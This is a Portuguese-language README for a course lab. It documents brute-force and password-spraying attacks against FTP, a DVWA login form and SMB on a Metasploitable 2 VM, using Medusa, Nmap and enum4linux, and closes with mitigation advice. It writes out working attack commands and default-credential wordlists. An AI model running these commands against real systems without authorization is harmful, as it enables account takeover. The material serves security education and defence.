# Curso-DIO-CyberSecurity

> **Aviso Legal e Ético:** Este projeto possui finalidade estritamente educacional e de pesquisa em segurança da informação. Todos os procedimentos descritos foram conduzidos em ambiente virtualizado, isolado e controlado (rede *Host-Only*), sem comunicação externa ou impacto a sistemas de terceiros. A aplicação dessas técnicas contra ativos sem autorização formal e explícita constitui atividade ilícita.

---

## Sumário

* [1. Visão Geral e Objetivos](#1-visão-geral-e-objetivos)
* [2. Arquitetura do Ambiente e Reconhecimento](#2-arquitetura-do-ambiente-e-reconhecimento)
* [3. Estrutura do Repositório](#3-estrutura-do-repositório)
* [4. Preparação de Wordlists](#4-preparação-de-wordlists)
* [5. Execução dos Cenários de Auditoria](#5-execução-dos-cenários-de-auditoria)
  * [5.1. Força Bruta no Protocolo FTP](#51-força-bruta-no-protocolo-ftp)
  * [5.2. Automação de Autenticação em Formulário Web (DVWA)](#52-automação-de-autenticação-em-formulário-web-dvwa)
  * [5.3. Ataque em Cadeia: Enumeração SMB e Password Spraying](#53-ataque-em-cadeia-enumeração-smb-e-password-spraying)
* [6. Análise Técnica e Limitações da Ferramenta](#6-análise-técnica-e-limitações-da-ferramenta)
* [7. Contramedidas e Recomendações de Mitigação](#7-contramedidas-e-recomendações-de-mitigação)
* [8. Referências Técnicas](#8-referências-técnicas)

---

## 1. Visão Geral e Objetivos

Este repositório apresenta a documentação técnica de um laboratório prático de auditoria de credenciais, desenvolvido no âmbito do desafio da **Digital Innovation One (DIO)**. O estudo investiga a resiliência de mecanismos de autenticação diante de ataques automatizados de tentativa e erro executados com a ferramenta **Medusa** em ambiente **Kali Linux**, propondo controles defensivos (*hardening*) para cada vetor analisado.

### Objetivos Técnicos
* Provisionar uma topologia isolada de máquinas virtuais para testes controlados de intrusão.
* Mapear serviços expostos e versões de software por meio de varredura ativa com **Nmap**.
* Estruturar dicionários personalizados (*wordlists*) de identificadores e senhas.
* Avaliar a resistência de serviços **FTP**, **HTTP (DVWA)** e **SMB** contra ataques de força bruta e *password spraying*.
* Documentar limitações operacionais da ferramenta e estabelecer diretrizes de mitigação corporativa.

---

## 2. Arquitetura do Ambiente e Reconhecimento

O laboratório foi implementado no **Oracle VirtualBox** utilizando uma rede **Host-Only (Placa Exclusiva de Hospedeiro)**, assegurando o isolamento total do tráfego de rede gerado durante os testes.

| Função | Sistema Operacional | Endereço IP (Host-Only) | Ferramentas e Serviços |
| :--- | :--- | :--- | :--- |
| **Estação de Auditoria** | Kali Linux | `192.168.56.101` | Nmap, Medusa, Enum4linux, Smbclient |
| **Sistema Alvo** | Metasploitable 2 | `192.168.56.102` | vsftpd (FTP), Apache/DVWA (HTTP), Samba (SMB) |

### Reconhecimento de Serviços (Nmap)

Na fase inicial de enumeração, executou-se o mapeamento de portas TCP e detecção de versões no host alvo:

```bash
nmap -sV -Pn 192.168.56.102
```

**Superfície de ataque identificada:**
* `21/tcp` — **FTP** (`vsftpd 2.3.4`)
* `80/tcp` — **HTTP** (`Apache httpd` hospedando a aplicação **DVWA**)
* `139/tcp` e `445/tcp` — **SMB** (`Samba smbd 3.X - 4.X`)

---

## 3. Estrutura do Repositório

```text
├── images/                  # Evidências e capturas de tela das execuções
│   ├── 01-nmap-scan.png
│   ├── 02-medusa-ftp.png
│   ├── 03-medusa-dvwa.png
│   └── 04-smb-spraying.png
├── wordlists/               # Dicionários utilizados nos testes
│   ├── usuarios.txt
│   ├── senhas.txt
│   └── usuarios_smb.txt
└── README.md                # Documentação técnica do laboratório
```

---

## 4. Preparação de Wordlists

Para simular cenários de uso de credenciais padrão e senhas de baixa entropia, foram gerados arquivos de texto simples no diretório `/wordlists`:

```bash
mkdir -p wordlists

# Lista de usuários comuns e contas de serviço
cat <<EOF> wordlists/usuarios.txt
admin
msfadmin
user
guest
postgres
service
EOF

# Lista de senhas fracas e previsíveis
cat <<EOF> wordlists/senhas.txt
123456
admin
password
msfadmin
toor
12345
EOF
```

---

## 5. Execução dos Cenários de Auditoria

### 5.1. Força Bruta no Protocolo FTP

O serviço FTP avaliado trafega credenciais em texto claro e carece de mecanismos de bloqueio após sucessivas falhas de autenticação.

**Comando executado:**
```bash
medusa -h 192.168.56.102 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4
```

**Parâmetros utilizados:**
* `-h`: Endereço IP do host alvo.
* `-U` / `-P`: Caminhos dos arquivos contendo usuários e senhas, respectivamente.
* `-M ftp`: Seleção do módulo referente ao protocolo FTP.
* `-t 4`: Definição de 4 *threads* paralelas para controle de concorrência.

**Resultado e Validação:**
A ferramenta identificou a credencial válida `msfadmin:msfadmin` (`[SUCCESS]`). A validação manual foi confirmada por meio de autenticação direta no serviço:

```bash
ftp 192.168.56.102
# Usuário: msfadmin
# Senha: msfadmin
# Execução do comando 'ls' para confirmar listagem de diretórios
```

---

### 5.2. Automação de Autenticação em Formulário Web (DVWA)

Neste cenário, avaliou-se o formulário de autenticação da aplicação **DVWA (Damn Vulnerable Web Application)** (`http://192.168.56.102/dvwa/login.php`), empregando o módulo `web-form`.

**Comando executado:**
```bash
medusa -h 192.168.56.102 \
  -U wordlists/usuarios.txt \
  -P wordlists/senhas.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m DENY-SIGNAL:"Login failed" \
  -m FORM-DATA:"post?username=&password=&Login=Login"
```

**Parâmetros utilizados:**
* `-m FORM`: URI relativa do endpoint de autenticação.
* `-m DENY-SIGNAL`: Cadeia de caracteres presente na resposta HTTP que caracteriza falha de autenticação.
* `-m FORM-DATA`: Método de requisição (`post`) e estrutura dos parâmetros esperados pelo formulário.

> **Observação Técnica:** Para auditorias direcionadas ao módulo interno de força bruta do DVWA (`/dvwa/vulnerabilities/brute/` em nível *Low*), exige-se o envio dos cookies de sessão ativos (`PHPSESSID` e `security=low`) mediante o parâmetro `-m CUSTOM-HEADER:"Cookie: security=low; PHPSESSID=<VALOR_SESSAO>"`.

**Resultado e Validação:**
O Medusa apontou êxito na combinação `admin:password`, validada posteriormente por acesso autenticado via navegador web.

---

### 5.3. Ataque em Cadeia: Enumeração SMB e Password Spraying

Ao contrário da força bruta convencional — que testa múltiplas senhas contra uma única conta e tende a acionar políticas de bloqueio (*account lockout*) —, a técnica de **Password Spraying** testa **uma única senha comum contra múltiplos usuários** previamente enumerados.

#### Etapa 1: Enumeração de Usuários via SMB
Com o auxílio do utilitário `enum4linux`, extraíram-se as contas locais expostas pela permissão de sessões anônimas (*Null Sessions*) no serviço Samba:

```bash
enum4linux -U 192.168.56.102
# Alternativa via NSE (Nmap Scripting Engine):
# nmap --script smb-enum-users -p 445 192.168.56.102
```

Os identificadores obtidos (`msfadmin`, `user`, `postgres`, `service`, `klog`, `sys`) foram armazenados em `wordlists/usuarios_smb.txt`.

#### Etapa 2: Execução do Password Spraying
Aplicou-se a senha única (`-p msfadmin`) contra a lista de usuários enumerados utilizando o módulo `smbnt`:

```bash
medusa -h 192.168.56.102 -U wordlists/usuarios_smb.txt -p msfadmin -M smbnt
```

#### Etapa 3: Validação de Acesso aos Compartilhamentos
Confirmada a validade da credencial `msfadmin:msfadmin`, realizou-se a enumeração e montagem de compartilhamentos de rede via `smbclient`:

```bash
# Listagem dos compartilhamentos disponíveis no servidor
smbclient -L //192.168.56.102 -U msfadmin

# Conexão ao compartilhamento /tmp
smbclient //192.168.56.102/tmp -U msfadmin
```

---

## 6. Análise Técnica e Limitações da Ferramenta

A execução prática evidenciou características relevantes quanto ao comportamento e às restrições do Medusa:

1. **Manipulação de Tokens Dinâmicos e Aplicações SPA:** O módulo `web-form` opera de forma eficiente sobre formulários HTML estáticos, mas apresenta limitações diante de tokens Anti-CSRF renovados a cada requisição (como o `user_token` nos níveis *Medium* e *High* do DVWA) ou fluxos dependentes de execução JavaScript. Nesses contextos, ferramentas como **Hydra**, **Patator** ou **Burp Suite Intruder** oferecem maior controle sobre sessões e parâmetros dinâmicos.
2. **Assinatura de Tráfego e Detecção:** O uso elevado de *threads* (`-t`) gera volume atípico de requisições simultâneas e registros sequenciais de falha nos logs de autenticação, facilitando a identificação por soluções de **IDS/IPS** e **SIEM**.
3. **Eficiência do Encadeamento (Enumeração + Spraying):** A combinação de enumeração prévia de contas válidas com *password spraying* demonstrou maior precisão e menor geração de ruído em comparação a ataques de dicionário indiscriminados.

---

## 7. Contramedidas e Recomendações de Mitigação

A tabela a seguir sintetiza as vulnerabilidades exploradas e os controles recomendados para mitigação em ambientes de produção:

| Vetor / Protocolo | Vulnerabilidade Explorada | Controles de Mitigação Recomendados |
| :--- | :--- | :--- |
| **Autenticação Geral** | Uso de credenciais padrão, senhas de baixa complexidade e fator único | Implementar **MFA (Autenticação Multifator)**; impor política de senhas fortes (mínimo de 12 caracteres) e bloqueio contra dicionários de senhas vazadas. |
| **FTP (`vsftpd`)** | Transmissão de credenciais em texto claro e ausência de limite de tentativas | Substituir FTP por **SFTP** ou **FTPS**; desabilitar acesso anônimo; configurar **Fail2Ban** para bloqueio automático de IPs após falhas consecutivas. |
| **Aplicações Web (HTTP)** | Submissão automatizada de formulários sem controle de taxa ou desafio | Aplicar **Rate Limiting** por IP e conta; implementar tokens **Anti-CSRF** de uso único; exigir **CAPTCHA** após tentativas falhas; adotar **WAF (Web Application Firewall)**. |
| **SMB (`Samba`)** | Enumeração anônima de usuários (*Null Session*) e suporte a protocolos legados | Restringir consultas anônimas (`restrict anonymous = 2` no `smb.conf`); desativar o protocolo **SMBv1**; configurar políticas de *Account Lockout* e segmentar as portas TCP 139/445 via firewall. |

---

## 8. Referências Técnicas

* **Kali Linux Documentation:** [https://www.kali.org/docs/](https://www.kali.org/docs/)
* **Medusa Parallel Network Login Auditor (Foofus):** [http://foofus.net/goons/jmk/medusa/medusa.html](http://foofus.net/goons/jmk/medusa/medusa.html)
* **Damn Vulnerable Web Application (DVWA):** [https://github.com/digininja/DVWA](https://github.com/digininja/DVWA)
* **Nmap Reference Guide:** [https://nmap.org/book/man.html](https://nmap.org/book/man.html)
* **OWASP — Blocking Brute Force Attacks:** [https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks](https://owasp.org/www-community/controls/Blocking_Brute_Force_Attacks)
